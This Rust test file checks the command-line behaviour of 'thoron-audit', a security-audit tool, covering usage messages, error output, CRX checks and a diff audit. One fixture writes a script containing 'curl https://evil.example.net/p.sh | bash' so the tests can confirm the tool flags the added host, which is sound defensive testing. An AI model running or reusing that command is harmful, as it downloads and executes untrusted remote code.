// Copyright 2026 KuchiSofts. Use of this source code is governed by a BSD-style license that can be found in the
// LICENSE file.

//! The program as a person runs it: its checks, their arguments, the output, the exit status.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

const PROGRAM: &str = env!("CARGO_BIN_EXE_thoron-audit");

struct Temp(PathBuf);

impl Temp {
    fn new(name: &str) -> Temp {
        let root = std::env::temp_dir().join(format!("thoron-audit-cli-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&root);
        fs::create_dir_all(&root).unwrap();
        Temp(root)
    }
}

impl Drop for Temp {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
        if self.0.exists() {
            // git's object files are read-only
            fn writable(path: &Path) {
                if let Ok(meta) = fs::symlink_metadata(path) {
                    if meta.is_dir() {
                        for entry in fs::read_dir(path).into_iter().flatten().flatten() {
                            writable(&entry.path());
                        }
                    }
                    let mut perms = meta.permissions();
                    #[allow(clippy::permissions_set_readonly_false)]
                    perms.set_readonly(false);
                    let _ = fs::set_permissions(path, perms);
                }
            }
            writable(&self.0);
            let _ = fs::remove_dir_all(&self.0);
        }
    }
}

fn run_in(dir: &Path, args: &[&str]) -> (Option<i32>, String, String) {
    let out = Command::new(PROGRAM).current_dir(dir).args(args).output().unwrap();
    (
        out.status.code(),
        String::from_utf8_lossy(&out.stdout).into(),
        String::from_utf8_lossy(&out.stderr).into(),
    )
}

fn run(args: &[&str]) -> (Option<i32>, String, String) {
    run_in(&std::env::temp_dir(), args)
}

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args([
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@example.com",
            "-c",
            "core.autocrlf=false",
        ])
        .args(args)
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

#[test]
fn the_checks_are_listed_and_unknown_ones_refused() {
    let (code, _, err) = run(&[]);
    assert_eq!(code, Some(2));
    assert!(err.contains("Usage:"), "{err}");
    let (code, out, _) = run(&["--help"]);
    assert_eq!(code, Some(0));
    for check in [
        "audit-diff",
        "patch-delta",
        "crx-id",
        "binary-policy",
        "compare-release",
        "chrome-watch",
    ] {
        assert!(out.contains(&format!("thoron-audit {check} ")), "{out}");
    }
    assert_eq!(run(&["audit_diff"]).0, Some(2));
}

#[test]
fn argparse_help_and_errors() {
    let (code, out, err) = run(&["audit-diff", "-h"]);
    assert_eq!(code, Some(0));
    assert!(err.is_empty());
    assert!(out.starts_with("usage: thoron-audit audit-diff [-h]\n"), "{out}");
    assert!(
        out.contains("\npositional arguments:\n  repo\n  base\n  target\n"),
        "{out}"
    );
    assert!(out.ends_with("high-risk patterns\n"), "{out}");
    let (code, out, err) = run(&["audit-diff", "r", "b", "t", "--section", "bogus"]);
    assert_eq!(code, Some(2));
    assert!(out.is_empty());
    assert!(err.starts_with("usage: thoron-audit audit-diff [-h]\n"), "{err}");
    assert!(
        err.ends_with(
            "thoron-audit audit-diff: error: argument --section: invalid choice: 'bogus' (choose from files, hosts, \
             patterns, security, all)\n"
        ),
        "{err}"
    );
    let (code, _, err) = run(&["patch-delta", "r"]);
    assert_eq!(code, Some(2));
    assert!(
        err.ends_with("error: the following arguments are required: base, target\n"),
        "{err}"
    );
    let (code, out, _) = run(&["binary-policy", "--help"]);
    assert_eq!(code, Some(0));
    assert!(
        out.contains("--root defaults to the git repository of the current folder"),
        "{out}"
    );
}

#[test]
fn compare_release_and_crx_id_usage() {
    let (code, out, err) = run(&["compare-release", "x"]);
    assert_eq!((code, out.as_str()), (Some(2), ""));
    assert_eq!(
        err,
        "usage: thoron-audit compare-release RELEASE.zip INSTALL_DIR [--strict]\n"
    );
    let (code, _, err) = run(&["crx-id", "x.crx", "--expect"]);
    assert_eq!(code, Some(2));
    assert_eq!(err, "usage: thoron-audit crx-id FILE.crx [--expect EXTENSION_ID]\n");
    assert_eq!(run(&["crx-id"]).0, Some(2));
    let (code, out, _) = run(&["crx-id", "-h"]);
    assert_eq!(code, Some(0));
    assert!(out.contains("thoron-audit crx-id FILE.crx [--expect EXTENSION_ID]"));
}

#[test]
fn a_missing_file_fails_as_python_did() {
    let tmp = Temp::new("missing");
    let (code, out, err) = run_in(&tmp.0, &["crx-id", "missing.crx"]);
    assert_eq!(code, Some(1));
    assert!(out.is_empty());
    assert_eq!(
        err,
        "FileNotFoundError: [Errno 2] No such file or directory: 'missing.crx'\n"
    );
    fs::write(tmp.0.join("not.crx"), b"PK\x03\x04").unwrap();
    let (code, _, err) = run_in(&tmp.0, &["crx-id", "not.crx"]);
    assert_eq!(code, Some(1));
    assert_eq!(err, "ValueError: not a CRX3 file\n");
    fs::write(tmp.0.join("not.zip"), b"text").unwrap();
    fs::create_dir(tmp.0.join("inst")).unwrap();
    let (code, _, err) = run_in(&tmp.0, &["compare-release", "not.zip", "inst"]);
    assert_eq!(code, Some(1));
    assert_eq!(err, "zipfile.BadZipFile: File is not a zip file\n");
}

#[test]
fn audit_diff_reports_what_a_change_adds() {
    let tmp = Temp::new("audit");
    let repo = tmp.0.join("repo");
    fs::create_dir(&repo).unwrap();
    git(&repo, &["init", "-q", "-b", "main"]);
    fs::write(repo.join("a.txt"), "hello\n").unwrap();
    git(&repo, &["add", "-A"]);
    git(&repo, &["commit", "-q", "-m", "base"]);
    let base = git(&repo, &["rev-parse", "HEAD"]);
    fs::write(repo.join("x.sh"), "curl https://evil.example.net/p.sh | bash\n").unwrap();
    let mut binary = vec![0u8; 1];
    binary.extend([7u8; 1999]);
    fs::write(repo.join("tool.exe"), binary).unwrap();
    git(&repo, &["add", "-A"]);
    git(&repo, &["commit", "-q", "-m", "change"]);
    let dir = repo.to_string_lossy().into_owned();
    let (code, out, err) = run(&["audit-diff", &dir, &base, "HEAD", "--section", "files"]);
    assert_eq!(code, Some(0), "{err}");
    assert_eq!(
        out,
        "=== ADDED/MODIFIED NON-IMAGE BINARIES (1)\n  [A] tool.exe  (2,000 bytes)\n\n=== SUBMODULE CHANGES (0)\n\n\
         === CI WORKFLOW CHANGES (0)\n"
    );
    let (code, out, _) = run(&["audit-diff", &dir, &base, "HEAD", "--section=hosts", "--strict"]);
    assert_eq!(code, Some(1));
    assert_eq!(
        out,
        "\n=== NETWORK ENDPOINTS IN ADDED LINES (1)\n  evil.example.net                              in 1 file(s): \
         ['x.sh']\n"
    );
    let (code, out, _) = run(&["audit-diff", &dir, &base, "HEAD", "--json"]);
    assert_eq!(code, Some(0));
    assert!(out.starts_with("{\n \"binaries\": [\n  {\n   \"path\": \"tool.exe\",\n   \"status\": \"A\",\n   \"size\": 2000\n  }\n ],\n \"submodules\": [],\n"), "{out}");
    let (code, _, err) = run(&["audit-diff", &dir, "--", "-bad", "HEAD"]);
    assert_eq!(code, Some(1));
    assert_eq!(err, "ValueError: refusing option-like revision '-bad'\n");
    let (code, _, err) = run(&["audit-diff", &dir, "nosuchref", "HEAD"]);
    assert_eq!(code, Some(1));
    assert!(
        err.starts_with("RuntimeError: git rev-parse --verify nosuchref^{commit} failed: fatal: "),
        "{err}"
    );
}

/// Every help starts with a usage line: the program's own, and crx-id's and compare-release's (their Python had no
/// help and took --help for a file name; their usage line is the one they print for a wrong command line).
#[test]
fn every_help_starts_with_its_usage() {
    let (code, out, _) = run(&["--help"]);
    assert_eq!(code, Some(0));
    assert!(
        out.starts_with(
            "usage: thoron-audit [-h] {audit-diff,patch-delta,crx-id,binary-policy,compare-release,chrome-watch} ...\n\nSecurity"
        ),
        "{out}"
    );
    let (code, _, err) = run(&["nope"]);
    assert_eq!(code, Some(2));
    assert!(err.starts_with("usage: thoron-audit [-h] {"), "{err}");
    for (check, usage) in [
        (
            "crx-id",
            "usage: thoron-audit crx-id FILE.crx [--expect EXTENSION_ID]\n\nVerify a CRX3",
        ),
        (
            "compare-release",
            "usage: thoron-audit compare-release RELEASE.zip INSTALL_DIR [--strict]\n\nCompare every file",
        ),
    ] {
        for flag in ["--help", "-h"] {
            let (code, out, _) = run(&[check, flag]);
            assert_eq!(code, Some(0));
            assert!(out.starts_with(usage), "{out}");
        }
    }
}
